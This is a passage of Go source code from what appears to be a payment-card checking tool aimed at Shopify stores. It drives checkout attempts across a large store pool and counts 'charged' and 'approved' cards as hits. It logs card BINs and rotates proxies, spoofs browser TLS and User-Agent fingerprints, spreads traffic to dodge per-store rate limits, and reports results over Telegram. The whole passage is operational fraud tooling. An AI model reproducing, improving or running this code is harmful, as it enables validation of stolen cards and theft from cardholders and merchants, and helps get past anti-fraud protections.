	}
	return "OTP_REQUIRED"
}

// sitePickStateMap holds the pacing state per canonical store identity.
var sitePickStateMap = map[string]*SitePickState{}

// siteStatLocked returns the counter record of a canonical key, creating it.
// The caller must hold siteHealthMu.
func siteStatLocked(key string) *SiteStat {
	st := siteStatsMap[key]
	if st == nil {
		st = &SiteStat{}
		siteStatsMap[key] = st
	}
	return st
}

// sitePickStateLocked returns the pacing record of a canonical key, creating
// it. The caller must hold siteHealthMu.
func sitePickStateLocked(key string) *SitePickState {
	ps := sitePickStateMap[key]
	if ps == nil {
		ps = &SitePickState{}
		sitePickStateMap[key] = ps
	}
	return ps
}

// siteErrorCooldown returns the backoff for an error streak of n failures:
// 5s, 10s, 20s, 40s, 80s, then capped at 120s.
func siteErrorCooldown(streak int32) int64 {
	if streak < 1 {
		return 0
	}
	s := streak - 1
	if s > 5 {
		s = 5
	}
	secs := int64(siteErrorCooldownBase) << uint(s)
	if secs > siteErrorCooldownMax {
		secs = siteErrorCooldownMax
	}
	return secs * int64(time.Second)
}

// recordSiteResult updates the outcome counters of one site after a checkout
// attempt. outcome is one of "charged", "approved", "declined" or "error";
// any other value is counted as an error (the Python reference counts the
// RETRY status the same way).
//
// "declined" is deliberately neutral for health: a decline means the store
// worked and the bank answered, so it says nothing about the store. Only hard
// site-side failures ("error") build the error streak and trigger the
// cooldown; a success or a decline clears the streak.
//
// Returns false when siteURL carries no host. Never panics.
func recordSiteResult(siteURL, outcome string) bool {
	key := siteCanonKey(siteURL)
	if key == "" {
		return false
	}
	now := time.Now().Unix()
	siteHealthMu.Lock()
	defer siteHealthMu.Unlock()
	st := siteStatLocked(key)
	ps := sitePickStateLocked(key)
	switch outcome {
	case "charged":
		st.Charged++
		ps.ErrorStreak = 0
		ps.CooldownUntil = 0
	case "approved":
		st.Approved++
		ps.ErrorStreak = 0
		ps.CooldownUntil = 0
	case "declined":
		st.Declined++
		ps.ErrorStreak = 0
		ps.CooldownUntil = 0
	default:
		st.Errors++
		ps.ErrorStreak++
		ps.CooldownUntil = time.Now().UnixNano() + siteErrorCooldown(ps.ErrorStreak)
	}
	st.LastTS = now
	return true
}

var (
	apiActionReCaptcha  = regexp.MustCompile(`CaptchaChallenge|"CAPTCHA"`)
	apiActionRe3DS      = regexp.MustCompile(`CompletePaymentChallenge|ThreeDSecureChallenge|THREE_D_SECURE|OffsitePaymentChallenge`)
	apiActionReOffer    = regexp.MustCompile(`"offerType"\s*:\s*"([^"]+)"`)
	apiActionReTypename = regexp.MustCompile(`(?s)"action"\s*:\s*\{[^}]*"__typename"\s*:\s*"([^"]+)"`)
)

var (
	statTotal    atomic.Int64
	statHits     atomic.Int64
	statCharged  atomic.Int64
	statApproved atomic.Int64
	statDeclined atomic.Int64
	statErrors   atomic.Int64
	statInFlight atomic.Int64
)

// statStartTime marks the beginning of the uptime window.
var statStartTime = time.Now()

// statRecord counts one request outcome.
//
// Valid outcomes: "charged", "approved", "declined", "error", "hit".
// "charged" and "approved" also count as hits.
//
// It does NOT touch statTotal: the HTTP layer counts the request (or, for a
// batch, each card) exactly once so the total never double counts.
func statRecord(outcome string) {
	switch outcome {
	case "charged":
		statCharged.Add(1)
		statHits.Add(1)
	case "approved":
		statApproved.Add(1)
		statHits.Add(1)
	case "declined":
		statDeclined.Add(1)
	case "error":
		statErrors.Add(1)
	case "hit":
		statHits.Add(1)
	}
}

// siteDeadLocked reports whether the counter record shows a persistently
// failing store: enough samples and more than siteStatsErrorCap hard errors.
// Declines are excluded from the bad side on purpose (see recordSiteResult).
// The caller must hold siteHealthMu.
func siteDeadLocked(st *SiteStat, now int64) bool {
	if st == nil {
		return false
	}
	if now-st.LastTS > siteStatsTTLSeconds {
		return false // stale stats: the store gets a fresh chance
	}
	good := st.Charged + st.Approved
	bad := st.Errors
	samples := good + bad + st.Declined
	if samples < siteStatsMinSamples {
		return false
	}
	return float64(bad)/float64(samples) > siteStatsErrorCap
}

// statSnapshot returns the current counter values as a JSON-ready map.
// The in-flight counter is maintained directly through statInFlight.
func statSnapshot() map[string]any {
	total := statTotal.Load()
	hits := statHits.Load()
	rate := 0.0
	if total > 0 {
		rate = float64(hits) / float64(total) * 100
	}
	return map[string]any{
		"total":            total,
		"hits":             hits,
		"charged":          statCharged.Load(),
		"approved":         statApproved.Load(),
		"declined":         statDeclined.Load(),
		"errors":           statErrors.Load(),
		"in_flight":        statInFlight.Load(),
		"hit_rate_pct":     math.Round(rate*10) / 10,
		"uptime_sec":       int64(time.Since(statStartTime).Seconds()),
		"debug_store_size": apiDbgSize(),
	}
}

// siteHealthy reports whether a site may still be used. A site without stats
// is healthy. Entries older than the TTL are dropped so that a previously
// bad site gets a fresh chance. Other than that only hard site errors count:
// a decline is a working store.
// siteStatsSnapshot returns a copy of the tracked per site statistics.
func siteStatsSnapshot() map[string]SiteStat {
	siteHealthMu.Lock()
	defer siteHealthMu.Unlock()
	out := make(map[string]SiteStat, len(siteStatsMap))
	for k, v := range siteStatsMap {
		if v == nil {
			continue
		}
		out[k] = *v
	}
	return out
}

// apiDebugStep is one captured step of a failed checkout.
type apiDebugStep struct {
	Name string
	Body string
	TS   time.Time
}

// apiDebugEntry is a captured failed-checkout trace.
type apiDebugEntry struct {
	ID      string
	Site    string
	CardBin string
	Error   string
	Steps   []apiDebugStep
	TS      time.Time
}

// siteStatsTotal returns the number of tracked sites.
func siteStatsTotal() int {
	siteHealthMu.Lock()
	defer siteHealthMu.Unlock()
	return len(siteStatsMap)
}

// apiDebugStore keeps the most recent failure traces.
var apiDebugStore = map[string]*apiDebugEntry{}

// apiDebugMu guards apiDebugStore.
var apiDebugMu sync.Mutex

const (
	// apiDebugTTL is how long a trace is kept before auto-eviction.
	apiDebugTTL = 600 * time.Second
	// apiDebugMax is the maximum number of traces kept.
	apiDebugMax = 100
)

// evictSite drops a site from the in-memory pool and, when sourcePath points
// at a sites.json / sites.txt file, rewrites that file without the site.
//
// The file rewrite is atomic (temp file in the same directory + rename) so a
// concurrent eviction can never leave a truncated source file. A missing file
// is not an error.
//
// Returns true when the site was present in the in-memory pool.
func evictSite(siteURL, sourcePath string) bool {
	if strings.TrimSpace(siteURL) == "" {
		return false
	}
	// An eviction is a hard site-side failure. Recording it keeps the health
	// statistics and the pacing state consistent with the pool: a store that
	// is re-admitted later (deny-list TTL) starts out deprioritised instead
	// of looking pristine.
	recordSiteResult(siteURL, "error")

	pool := siteInfos()
	removed := false
	next := make(map[string]SiteInfo, len(pool))
	for k, v := range pool {
		if siteURLMatches(k, siteURL) {
			removed = true
			continue
		}
		next[k] = v
	}
	storeSitePool(next)

	if sourcePath != "" {
		lower := strings.ToLower(sourcePath)
		switch {
		case strings.HasSuffix(lower, ".json"):
			evictRewriteJSONFile(sourcePath, siteURL)
		case strings.HasSuffix(lower, ".txt"):
			evictRewriteTxtFile(sourcePath, siteURL)
		}
	}
	return removed
}

// apiDbgSave stores a failed checkout trace and returns its new id.
// Expired traces are evicted first, then the oldest traces are dropped
// while the store is at capacity.
func apiDbgSave(site, cardBin, errMsg string, steps []apiDebugStep) string {
	apiDebugMu.Lock()
	defer apiDebugMu.Unlock()

	now := time.Now()

	// Evict expired traces.
	for k, v := range apiDebugStore {
		if now.Sub(v.TS) > apiDebugTTL {
			delete(apiDebugStore, k)
		}
	}

	// Evict the oldest traces while at capacity.
	for len(apiDebugStore) >= apiDebugMax {
		oldestKey := ""
		var oldestTS time.Time
		for k, v := range apiDebugStore {
			if oldestKey == "" || v.TS.Before(oldestTS) {
				oldestKey = k
				oldestTS = v.TS
			}
		}
		if oldestKey == "" {
			break
		}
		delete(apiDebugStore, oldestKey)
	}

	id := apiDbgNewID()
	cp := make([]apiDebugStep, len(steps))
	copy(cp, steps)
	apiDebugStore[id] = &apiDebugEntry{
		ID:      id,
		Site:    site,
		CardBin: cardBin,
		Error:   errMsg,
		Steps:   cp,
		TS:      now,
	}
	return id
}

// apiDbgNewID builds a random trace id.
func apiDbgNewID() string {
	b := make([]byte, 8)
	if _, err := crand.Read(b); err == nil {
		return hex.EncodeToString(b)
	}
	return strconv.FormatInt(time.Now().UnixNano(), 36)
}

// evictRewriteJSONFile rewrites a sites.json file without the evicted site.
func evictRewriteJSONFile(path, siteURL string) {
	data, err := os.ReadFile(path)
	if err != nil {
		return // missing file is not an error
	}
	var entries []json.RawMessage
	if err := json.Unmarshal(data, &entries); err != nil {
		return // malformed file, leave it alone
	}
	kept := make([]json.RawMessage, 0, len(entries))
	changed := false
	for _, raw := range entries {
		if evictJSONEntryMatches(raw, siteURL) {
			changed = true
			continue
		}
		kept = append(kept, raw)
	}
	if !changed {
		return
	}
	var buf bytes.Buffer
	enc := json.NewEncoder(&buf)
	enc.SetEscapeHTML(false)
	enc.SetIndent("", "  ")
	if err := enc.Encode(kept); err != nil {
		return
	}
	siteAtomicWriteFile(path, buf.Bytes())
}

// apiDbgList returns the live traces, newest first.
func apiDbgList() []apiDebugEntry {
	apiDebugMu.Lock()
	defer apiDebugMu.Unlock()

	now := time.Now()
	out := make([]apiDebugEntry, 0, len(apiDebugStore))
	for _, v := range apiDebugStore {
		if now.Sub(v.TS) >= apiDebugTTL {
			continue
		}
		out = append(out, *v)
	}
	sort.Slice(out, func(i, j int) bool {
		return out[i].TS.After(out[j].TS)
	})
	return out
}

// apiDbgGet returns a single trace by id. Expired traces are reported as
// missing.
func apiDbgGet(id string) (apiDebugEntry, bool) {
	apiDebugMu.Lock()
	defer apiDebugMu.Unlock()

	e, ok := apiDebugStore[id]
	if !ok {
		return apiDebugEntry{}, false
	}
	if time.Since(e.TS) > apiDebugTTL {
		return apiDebugEntry{}, false
	}
	return *e, true
}

// evictJSONEntryMatches reports whether a sites.json entry points at the
// evicted site.
func evictJSONEntryMatches(raw json.RawMessage, siteURL string) bool {
	var obj map[string]json.RawMessage
	if err := json.Unmarshal(raw, &obj); err != nil {
		return false
	}
	site, ok := obj["Site"]
	if !ok {
		return false
	}
	return siteURLMatches(siteRawToString(site), siteURL)
}

// apiDbgSize returns the number of stored traces.
func apiDbgSize() int {
	apiDebugMu.Lock()
	defer apiDebugMu.Unlock()
	return len(apiDebugStore)
}

// apiHandleDebugList serves GET /debug - the list of captured traces.
func apiHandleDebugList(w http.ResponseWriter, r *http.Request) {
	entries := apiDbgList()
	now := time.Now()

	failures := make([]map[string]any, 0, len(entries))
	for _, e := range entries {
		names := make([]string, 0, len(e.Steps))
		for _, s := range e.Steps {
			names = append(names, s.Name)
		}
		failures = append(failures, map[string]any{
			"id":       e.ID,
			"site":     e.Site,
			"card_bin": e.CardBin,
			"error":    e.Error,
			"age_s":    int(now.Sub(e.TS).Seconds()),
			"steps":    names,
		})
	}

	apiJSONResp(w, http.StatusOK, map[string]any{
		"count":    len(failures),
		"failures": failures,
	})
}

// evictRewriteTxtFile rewrites a plain URL list without the evicted site.
func evictRewriteTxtFile(path, siteURL string) {
	data, err := os.ReadFile(path)
	if err != nil {
		return // missing file is not an error
	}
	lines := strings.Split(string(data), "\n")
	kept := make([]string, 0, len(lines))
	changed := false
	for _, ln := range lines {
		trimmed := strings.TrimSpace(ln)
		if trimmed != "" && !strings.HasPrefix(trimmed, "#") && siteURLMatches(trimmed, siteURL) {
			changed = true
			continue
		}
		kept = append(kept, ln)
	}
	if !changed {
		return
	}
	siteAtomicWriteFile(path, []byte(strings.Join(kept, "\n")))
}

// apiHandleDebugDetail serves GET /debug/{id} - the full trace of one
// failed checkout. The id is taken from the URL path suffix after "/debug/".
func apiHandleDebugDetail(w http.ResponseWriter, r *http.Request) {
	path := ""
	if r != nil && r.URL != nil {
		path = r.URL.Path
	}
	id := apiDebugIDFromPath(path)
	if id == "" {
		apiJSONResp(w, http.StatusNotFound, map[string]string{
			"error": "not found or expired (TTL=10min)",
		})
		return
	}

	entry, ok := apiDbgGet(id)
	if !ok {
		apiJSONResp(w, http.StatusNotFound, map[string]string{
			"error": "not found or expired (TTL=10min)",
		})
		return
	}

	steps := make([]map[string]any, 0, len(entry.Steps))
	for _, s := range entry.Steps {
		body := any(s.Body)
		if json.Valid([]byte(s.Body)) {
			body = json.RawMessage(s.Body)
		}
		steps = append(steps, map[string]any{
			"step": s.Name,
			"body": body,
			"ts":   s.TS.UTC().Format(time.RFC3339),
		})
	}

	apiJSONResp(w, http.StatusOK, map[string]any{
		"id":       entry.ID,
		"site":     entry.Site,
		"card_bin": entry.CardBin,
		"error":    entry.Error,
		"ts":       entry.TS.Unix(),
		"ts_iso":   entry.TS.UTC().Format(time.RFC3339),
		"steps":    steps,
	})
}

// siteAtomicWriteFile writes data to path through a temp file in the same
// directory followed by a rename, so readers never observe a partial file.
func siteAtomicWriteFile(path string, data []byte) {
	dir := filepath.Dir(path)
	base := filepath.Base(path)
	tmp, err := os.CreateTemp(dir, base+".tmp-*")
	if err != nil {
		log.Printf("[sites] could not create temp file for %s: %v", path, err)
		return
	}
	tmpName := tmp.Name()
	cleanup := func() {
		tmp.Close()
		os.Remove(tmpName)
	}
	if _, err := tmp.Write(data); err != nil {
		cleanup()
		log.Printf("[sites] could not write temp file for %s: %v", path, err)
		return
	}
	if err := tmp.Close(); err != nil {
		os.Remove(tmpName)
		log.Printf("[sites] could not close temp file for %s: %v", path, err)
		return
	}
	// keep the permissions of the file we replace
	if st, err := os.Stat(path); err == nil {
		os.Chmod(tmpName, st.Mode().Perm())
	}
	if err := os.Rename(tmpName, path); err != nil {
		os.Remove(tmpName)
		log.Printf("[sites] could not replace %s: %v", path, err)
		return
	}
}

// apiDebugIDFromPath extracts the trace id from the URL path suffix after
// "/debug/".
func apiDebugIDFromPath(path string) string {
	i := strings.Index(path, "/debug/")
	if i < 0 {
		return ""
	}
	rest := path[i+len("/debug/"):]
	if j := strings.Index(rest, "/"); j >= 0 {
		rest = rest[:j]
	}
	return strings.TrimSpace(rest)
}

// sitePriceTier maps a site to its price tier. Sites without a known price
// are treated as the mid tier.
func sitePriceTier(info SiteInfo) int {
	if !info.PriceKnown {
		return siteTierMid
	}
	switch {
	case info.Price <= siteTierBudgetMax:
		return siteTierBudget
	case info.Price <= siteTierMidMax:
		return siteTierMid
	default:
		return siteTierHigh
	}
}

// apiJSONResp writes a JSON response with the given status code.
func apiJSONResp(w http.ResponseWriter, code int, v interface{}) {
	w.Header().Set("Content-Type", "application/json")
	w.WriteHeader(code)
	enc := json.NewEncoder(w)
	enc.SetEscapeHTML(false)
	_ = enc.Encode(v)
}

// siteCandidate is one selectable pool entry during a weighted pick.
type siteCandidate struct {
	url    string
	tier   int
	weight float64
}

// siteVitalsLocked returns the selection weight of a store plus its two hard
// signals: cooling (recently failed, short backoff still running) and dead
// (persistently failing). Declines are neutral: a decline proves the store
// worked and the bank answered.
//
// nowSec is the unix second clock used by the checkout statistics, nowNano the
// unix nanosecond clock used by the pacing state.
//
// The caller must hold siteHealthMu.
func siteVitalsLocked(st *SiteStat, ps *SitePickState, nowSec, nowNano int64) (weight float64, cooling, dead bool) {
	weight = 1.0
	if st != nil && nowSec-st.LastTS <= siteStatsTTLSeconds {
		good := st.Charged + st.Approved
		bad := st.Errors
		if good+bad > 0 {
			// Laplace smoothed success ratio of the site-side outcomes, so a
			// single early error cannot bury an otherwise good store.
			weight = float64(good+1) / float64(good+bad+2)
		}
		dead = siteDeadLocked(st, nowSec)
	}
	if ps != nil {
		if ps.CooldownUntil > nowNano {
			cooling = true
		}
		if ps.ErrorStreak > 0 {
			streak := float64(ps.ErrorStreak)
			if streak > 3 {
				streak = 3
			}
			weight *= math.Pow(0.4, streak)
		}
	}
	if weight < siteQualityFloor {
		weight = siteQualityFloor
	}
	return weight, cooling, dead
}

// siteTierShares distributes the pick probability over the price tiers.
//
// Each tier starts with its configured weight, but a tier can never absorb
// more than siteTierExposureCap times its size-fair share: a cheap tier with
// 20 of 1600 stores would otherwise take 60% of all traffic and get its carts
// rate limited. The weight a capped tier gives up is redistributed over the
// tiers that can still absorb it.
func siteTierShares(counts [3]int, total int) [3]float64 {
	weights := [3]float64{siteTierBudgetWeight, siteTierMidWeight, siteTierHighWeight}
	caps := [3]float64{}
	active := [3]bool{}
	for i := range weights {
		if counts[i] > 0 && total > 0 {
			caps[i] = siteTierExposureCap * float64(counts[i]) / float64(total)
			active[i] = true
		}
	}
	shares := [3]float64{}
	remaining := 1.0
	for iter := 0; iter < len(weights); iter++ {
		var sum float64
		for i := range weights {
			if active[i] {
				sum += weights[i]
			}
		}
		if sum <= 0 {
			break
		}
		capped := false
		for i := range weights {
			if !active[i] {
				continue
			}
			s := remaining * weights[i] / sum
			if s > caps[i] {
				shares[i] = caps[i]
				remaining -= caps[i]
				active[i] = false
				capped = true
			}
		}
		if !capped {
			for i := range weights {
				if active[i] {
					shares[i] = remaining * weights[i] / sum
				}
			}
			break
		}
	}
	return shares
}

// sitePickInTier picks one candidate of a tier, weighted by its quality, so
// stores that keep producing verdicts win over stores that keep failing.
func sitePickInTier(cands []siteCandidate, tier int) string {
	total := 0.0
	for _, c := range cands {
		if c.tier == tier {
			total += c.weight
		}
	}
	if total <= 0 {
		// No usable weight (should not happen, the floor is positive):
		// degrade to a uniform pick inside the tier.
		n := 0
		for _, c := range cands {
			if c.tier == tier {
				n++
			}
		}
		if n == 0 {
			return ""
		}
		k := rand.Intn(n)
		for _, c := range cands {
			if c.tier == tier {
				if k == 0 {
					return c.url
				}
				k--
			}
		}
		return ""
	}
	roll := rand.Float64() * total
	for _, c := range cands {
		if c.tier != tier {
			continue
		}
		roll -= c.weight
		if roll <= 0 {
			return c.url
		}
	}
	// Numerical fallback: last candidate of the tier.
	last := ""
	for _, c := range cands {
		if c.tier == tier {
			last = c.url
		}
	}
	return last
}

// siteChooseWeighted picks one candidate: first a price tier by its (capped)
// share, then a store inside that tier by quality weight.
func siteChooseWeighted(cands []siteCandidate, total int) string {
	if len(cands) == 0 {
		return ""
	}
	var counts [3]int
	for _, c := range cands {
		if c.tier >= 0 && c.tier < len(counts) {
			counts[c.tier]++
		}
	}
	shares := siteTierShares(counts, total)
	roll := rand.Float64()
	acc := 0.0
	chosen := -1
	for i := range shares {
		if counts[i] == 0 || shares[i] <= 0 {
			continue
		}
		acc += shares[i]
		if roll < acc {
			chosen = i
			break
		}
	}
	if chosen < 0 {
		// Roll landed past the accumulated shares (rounding): use the last
		// non empty tier so a candidate is always returned.
		for i := len(shares) - 1; i >= 0; i-- {
			if counts[i] > 0 {
				chosen = i
				break
			}
		}
	}
	if chosen < 0 {
		return ""
	}
	return sitePickInTier(cands, chosen)
}

// siteMarkPickLocked reserves a store for the next few seconds so concurrent
// workers pick a different one. The caller must hold siteHealthMu.
func siteMarkPickLocked(key string, nowNano int64, poolSize int) {
	if key == "" {
		return
	}
	sitePickStateLocked(key).LastPickTS = nowNano
	if len(sitePickStateMap) > 4*poolSize+256 {
		cutoff := nowNano - sitePickStatePruneAge
		for k, ps := range sitePickStateMap {
			if ps == nil || ps.LastPickTS < cutoff {
				delete(sitePickStateMap, k)
			}
		}
	}
}

// Scratch buffers reused by the pick. Only one pick runs at a time (it holds
// siteHealthMu), so a selection allocates nothing once the buffers have grown
// to the pool size. Without this, a 1600 store pool allocates ~40 KB per pick,
// which is tens of MB of garbage per batch.
var (
	siteCandScratch    = make([]siteCandidate, 0, 2048)
	siteCandLaxScratch = make([]siteCandidate, 0, 64)
)

// pickSiteFromPool selects a site from the pool.
//
// Filter chain:
//  1. max price ceiling (sites without a known price are excluded)
//  2. drop zero/near zero priced sites
//  3. drop sites already tried by this request
//  4. prefer healthy, not-cooling sites
//  5. weighted pick, two stages: staged candidates first, and only when they
//     are exhausted the cooling/dead ones, so the pool is never reported
//     empty while untried stores remain
//  6. inside a stage: price tier by capped share, then store by quality
//  7. the chosen store is reserved for sitePickSpreadWindow seconds
//
// Returns "" when nothing survives the filters.
func pickSiteFromPool(pool map[string]SiteInfo, tried map[string]bool, maxPrice float64, hasMaxPrice bool) string {
	if len(pool) == 0 {
		return ""
	}
	nowSec := time.Now().Unix()
	nowNano := time.Now().UnixNano()

	siteHealthMu.Lock()
	defer siteHealthMu.Unlock()

	strict := siteCandScratch[:0]
	relaxed := siteCandLaxScratch[:0]
	defer func() {
		siteCandScratch = strict[:0]
		siteCandLaxScratch = relaxed[:0]
	}()

	for url, info := range pool {
		if hasMaxPrice {
			// Python always knows the price, so a price ceiling excludes
			// the sites whose price is unknown.
			if !info.PriceKnown || info.Price > maxPrice {
				continue
			}
		}
		if info.PriceKnown && info.Price <= siteMinUsablePrice {
			continue
		}
		if tried != nil && tried[url] {
			continue
		}
		key := info.Key
		if key == "" {
			key = siteCanonKey(url)
		}
		weight, cooling, dead := siteVitalsLocked(siteStatsMap[key], sitePickStateMap[key], nowSec, nowNano)
		cand := siteCandidate{url: url, tier: sitePriceTier(info), weight: weight}
		if cooling || dead {
			relaxed = append(relaxed, cand)
			continue
		}
		// Load spreading: a store handed out moments ago is a poor choice
		// while other stores are idle (cart endpoint rate limits are per
		// store, not per pool). The weight scales with the store's age inside
		// the window, so even a pool smaller than the window rotates strictly
		// by "least recently handed out" instead of collapsing to uniform.
		if ps := sitePickStateMap[key]; ps != nil {
			if age := nowNano - ps.LastPickTS; age < sitePickSpreadWindow {
				cand.weight *= float64(age) / float64(sitePickSpreadWindow)
			}
		}
		strict = append(strict, cand)
	}

	chosen := siteChooseWeighted(strict, len(pool))
	if chosen == "" {
		chosen = siteChooseWeighted(relaxed, len(pool))
	}
	if chosen == "" {
		return ""
	}
	key := ""
	if info, ok := pool[chosen]; ok {
		key = info.Key
	}
	if key == "" {
		key = siteCanonKey(chosen)
	}
	siteMarkPickLocked(key, nowNano, len(pool))
	return chosen
}

var apiStartTime = time.Now()

var (
	sitesAtom atomic.Value // stores []string — zero-lock hot path
	binCache  sync.Map     // BIN -> BINInfo
	// pciSemaphore caps concurrent vault POSTs to checkout.pci.shopifyinc.com.
	// It is sized from maxWorkers in init() (ops.go) so the vault call can
	// never become the bottleneck behind the worker gate.
	pciSemaphore chan struct{}
)

// workerSem caps concurrent card-check goroutines at maxWorkers.
// Non-blocking acquire: if full -> 503 immediately so bot routes to next node.
// The channel itself is created in init() (ops.go) with the effective
// maxWorkers, because maxWorkers is read from the environment.
var workerSem chan struct{}

// activeWorkers is the REAL in-flight counter for /health.
// runtime.NumGoroutine() reports thousands of Go runtime goroutines - NOT card checks.
var activeWorkers atomic.Int64

// Telegram credentials are environment-only: SHOPMOD_TG_TOKEN +
// SHOPMOD_TG_CHAT_IDS (comma-separated). Empty values disable notifications.
var (
	tgBotToken = strings.TrimSpace(os.Getenv("SHOPMOD_TG_TOKEN"))
	tgChatIDs  = splitEnvList(os.Getenv("SHOPMOD_TG_CHAT_IDS"))
)

// splitEnvList splits a comma/space separated env list and drops blanks.
func splitEnvList(raw string) []string {
	var out []string
	for _, p := range strings.FieldsFunc(raw, func(r rune) bool { return r == ',' || r == ';' || r == ' ' }) {
		if p = strings.TrimSpace(p); p != "" {
			out = append(out, p)
		}
	}
	return out
}

// maxRetries is how many times to retry with a fresh site on infra/site errors.
// Wired from SHOPMOD_MAX_RETRIES (legacy MAX_RETRIES) in config.go.
var maxRetries = cfg.MaxRetries

// Runtime caps. Both can be overridden through the environment (see config.go):
//
//	SHOPMOD_MAX_WORKERS / MAX_WORKERS   - total goroutine cap (default 300)
//	SHOPMOD_BATCH_WORKERS / BATCH_WORKERS - per-batch goroutine cap (default 300)
//
// 300 is the largest value that survived a Standard-2X (1 GB) dyno under
// load; 600 OOM'd it (R15). Goroutines are mostly blocked on external HTTP
// I/O, so the limit is memory, not CPU.
var (
	maxWorkers   = 300
	batchWorkers = 300
)

func isCaptchaRequired(text string) bool {
	up := strings.ToUpper(text)
	for _, kw := range []string{"CAPTCHA_REQUIRED", `"CODE":"CAPTCHA_REQUIRED"`, "CAPTCHA CHALLENGE", "HCAPTCHA", "H-CAPTCHA"} {
		if strings.Contains(up, kw) {
			return true
		}
	}
	return false
}

// sanitizeMsg converts captcha messages and bare generic codes to CARD_DECLINED.
// Acts as the final safety net - no "UNKNOWN", "ERROR", etc. ever reach the API response.
func sanitizeMsg(msg string) string {
	if isCaptchaRequired(msg) {
		return "CARD_DECLINED"
	}
	if genericCodes[strings.ToUpper(strings.TrimSpace(msg))] {
		return "CARD_DECLINED"
	}
	return msg
}

// extractCleanResponse returns a short response code from a raw message
var _codeRe = regexp.MustCompile(`(?i)(PAYMENTS_[A-Z_]+|CARD_[A-Z_]+|[A-Z]+_[A-Z]+_[A-Z_]+|[A-Z]+_[A-Z_]+)`)

var _codeRe2 = regexp.MustCompile(`(?i)code["']?\s*[:=]\s*["']?([^"',]+)["']?`)

// genericCodes are bare Shopify codes that carry no real bank info - map to CARD_DECLINED
var genericCodes = map[string]bool{
	"UNKNOWN": true, "UNKNOWN_ERROR": true, "GENERIC_ERROR": true,
	"PAYMENT_FAILED": true, "ERROR": true, "FAILED": true,
}

func extractCleanResponse(msg string) string {
	if msg == "" {
		return "UNKNOWN_ERROR"
	}
	up := strings.ToUpper(strings.TrimSpace(msg))
	if genericCodes[up] {
		return "CARD_DECLINED"
	}
	if m := _codeRe.FindString(msg); m != "" && strings.Contains(m, "_") && len(m) < 50 {
		cleaned := strings.Trim(m, `{}:'" `)
		if genericCodes[strings.ToUpper(cleaned)] {
			return "CARD_DECLINED"
		}
		return cleaned
	}
	if ms := _codeRe2.FindStringSubmatch(msg); len(ms) > 1 {
		v := strings.TrimSpace(ms[1])
		if strings.Contains(v, "_") && len(v) < 50 {
			if genericCodes[strings.ToUpper(v)] {
				return "CARD_DECLINED"
			}
			return v
		}
	}
	if len(msg) > 50 {
		return msg[:50]
	}
	return msg
}

type ProductResult struct {
	Site             string
	Price            string
	VariantID        string
	RequiresShipping bool
	// Handle is the product's URL handle ("/products/<handle>"). The
	// storefront warm-up needs it to open the same product page a shopper
	// would have landed on before adding to cart.
	Handle string
}

var skipProductTypes = map[string]bool{
	"gift card": true, "gift cards": true, "gift_card": true, "gift_cards": true,
	"e-gift card": true, "egift card": true, "donation": true, "e-gift": true, "egift": true,
}

var skipHandleKeywords = []string{"gift-card", "giftcard", "gift_card", "e-gift", "egift", "donation"}

// fetchProductsWith pins the User-Agent/TLS/accept-language identity of the
// product lookup to the same profile the cart and checkout steps will use, so
// one card check looks like one browser instead of a new one per request. The
// cookie jar is shared between the proxy and the direct attempt for the same
// reason the main flow shares it: the Shopify session cookie set on the first
// hop has to survive the second.
func fetchProductsWith(ctx context.Context, domain, proxyStr string, uap UAProfile, acceptLang string, jar cookieJar) (*ProductResult, error) {
	if !strings.HasPrefix(domain, "http") {
		domain = "https://" + domain
	}
	proxyURL := buildProxyURL(proxyStr)

	tryFetch := func(px string) ([]map[string]interface{}, error) {
		// The card budget is the parent: a cancelled card aborts the fetch
		// immediately instead of waiting out the per-hop timeout.
		if ctx.Err() != nil {
			return nil, ctx.Err()
		}
		client, err := newTLSClientJar(px, uap.TLS, jar)
		if err != nil {
			return nil, err
		}
		req, _ := fhttp.NewRequest("GET", domain+"/products.json?limit=250", nil)
		req.Header = fhttp.Header{
			"accept":             []string{"application/json, text/javascript, */*; q=0.01"},
			"accept-language":    []string{acceptLang},
			"referer":            []string{domain + "/"},
			"x-requested-with":   []string{"XMLHttpRequest"},
			"sec-fetch-dest":     []string{"empty"},
			"sec-fetch-mode":     []string{"cors"},
			"sec-fetch-site":     []string{"same-origin"},
			fhttp.HeaderOrderKey: orderXHR,
		}
		applyUA(req.Header, uap)

		// A dead proxy must not eat the whole card budget: 5s on the proxy
		// hop, 8s on the direct hop. The previous 17s+17s pair was the main
		// reason cards hit the 25s handler deadline.
		fetchTimeout := 6 * time.Second
		if px != "" {
			fetchTimeout = 4 * time.Second
		}
		fctx, cancel := context.WithTimeout(ctx, fetchTimeout)
		defer cancel()
		req = req.WithContext(fctx)
		resp, err := client.Do(req)
		if err != nil {
			return nil, err
		}
		defer resp.Body.Close()
		// 429 / 503 - wait and retry once
		if resp.StatusCode == 429 || resp.StatusCode == 503 {
			io.Copy(io.Discard, resp.Body)
			resp.Body.Close()
			if !opsSleepCtx(ctx, time.Duration(400+rand.Intn(600))*time.Millisecond) {
				return nil, ctx.Err()
			}
			req2, _ := fhttp.NewRequest("GET", domain+"/products.json?limit=250", nil)
			req2.Header = req.Header
			ctx2, cancel2 := context.WithTimeout(ctx, fetchTimeout)
			defer cancel2()
			req2 = req2.WithContext(ctx2)
			resp2, err2 := client.Do(req2)
			if err2 != nil {
				return nil, err2
			}
			resp = resp2
			defer resp.Body.Close()
		}
		if resp.StatusCode != 200 {
			return nil, fmt.Errorf("HTTP %d", resp.StatusCode)
		}
		var data map[string]interface{}
		if err := json.NewDecoder(resp.Body).Decode(&data); err != nil {
			return nil, err
		}
		prods, _ := data["products"].([]interface{})
		var out []map[string]interface{}
		for _, p := range prods {
			if pm, ok := p.(map[string]interface{}); ok {
				out = append(out, pm)
			}
		}
		return out, nil
	}

	var products []map[string]interface{}
	var fetchErr error
	if proxyURL != "" {
		products, fetchErr = tryFetch(proxyURL)
		if fetchErr != nil && ctx.Err() == nil {
			// Only a proxy/transport fault poisons the proxy. A store-side
			// 429/422/401 here is the site's answer, not a dead egress.
			markProxyBadIfFault(proxyURL, fetchErr)
		}
	}
	if fetchErr != nil || products == nil {
		products, fetchErr = tryFetch("")
	}
	if fetchErr != nil {
		return nil, fmt.Errorf("site error: %s", fetchErr.Error())
	}
	if len(products) == 0 {
		return nil, fmt.Errorf("no products found")
	}

	scan := func(skipUnavail bool) *ProductResult {
		bestPrice := float64(-1)
		var best *ProductResult
		for _, prod := range products {
			ptype := strings.ToLower(fmt.Sprintf("%v", prod["product_type"]))
			handle := strings.ToLower(fmt.Sprintf("%v", prod["handle"]))
			if skipProductTypes[ptype] {
				continue
